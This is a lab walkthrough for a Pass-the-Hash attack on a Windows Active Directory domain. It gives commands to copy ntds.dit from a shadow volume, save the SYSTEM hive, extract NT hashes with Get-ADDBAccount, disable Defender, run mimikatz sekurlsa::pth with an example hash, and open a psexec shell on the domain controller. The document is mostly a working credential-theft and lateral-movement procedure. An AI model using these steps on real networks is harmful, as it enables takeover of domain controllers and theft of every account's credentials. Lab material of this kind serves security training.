## Pass the Hash
* Open an ADMINISTRATOR CMD window (not powershell) 
Make a directory to store files
**mkdir c:\extract**
* Create a Shadow Volume
**vssadmin create shadow /for=c:**
Make a note of the shadow volume number
* NTDS.dit is an Active Directory database file.  It cannot typically be accessed while AD is running.  Therefore, we can copy the ntdis.dit file from the shadow volume
**copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds\ntds.dit c:\Extract\ntds.dit**
Note: your Shadow Copy number may be different per your results from step 2
* NTDS.dit is encrypted, so we also need to get a copy of the key (the BOOTKEY) from the registry
Copy SYSTEM Hive
**reg SAVE HKLM\SYSTEM c:\Extract\sys**
1. In Powershell Window - cd to c:\extract  (it will help to be in that directory)

2. Get the bootkey: Set a variable to store the bootkey

**$key=Get-bootkey -SystemHivePath 'c:\extract\SYS'**
3. Extract account NT hashes from ntds.dit. 

**Get-ADDBAccount -All -DBPath 'C:\extract\ntds.dit' -BootKey $key**
Note: If you receive an error that the database is "not clean", try

**esentutl /p c:\extract\ntds.dit**
and the re-run the Get-ADDBAccount command

4. Make note of the NT Hash values for domain administrators and other accounts

VI: Pass the Hash on Windows 10 Domain Client

1. Log into the Windows 10 system as a domain admin

2. Open "edit local users and groups"

3. Add one of your non-admin Domain Users to the Local Administrators group

4. Log off - and log on as that user

5. Download and extract sysinternal pstools from https://docs.microsoft.com/en-us/sysinternals/downloads/pstools

6. Turn off Defender and\or add \Downloads as exclusion

7. Download and extract mimikatz_trunk.zip from https://github.com/gentilkiwi/mimikatz/releases

8. Test AD access: use psexec to validate the user does not have Domain Admin rights

**psexec \\dc-server-name ipconfig /all**
This should fail with access denied

9. Open a powershell prompt as an Administrator (run as admin)

10. Go to directory with mimikatz.exe and run

11. Test local admin rights from mimikatz prompt

**privilege::debug**
Should be "Privilege 20 OK"

12. Pass the Hash: Using pth option in mimikatz, we can try and open a cmd shell that will use the hash of an admin

Example command

**sekurlsa::pth /user:ag3 /domain:cyber.local /ntlm:1e7fbfddfc8deb16711d0777c29b7dcd**
user= a Domain Admin Account

domain= your domain name

ntlm= the NT Hash of your admin user from GET-ADDBAccount on the AD Server

13. From the new command prompt, try psexec again

**psexec \\dc-server-name ipconfig /all**
It should now work!

14. From the new command prompt, try

**psexec \\dc-server-name cmd.exe**
now you should have a command prompt on the DC!  Try "whoami" to verify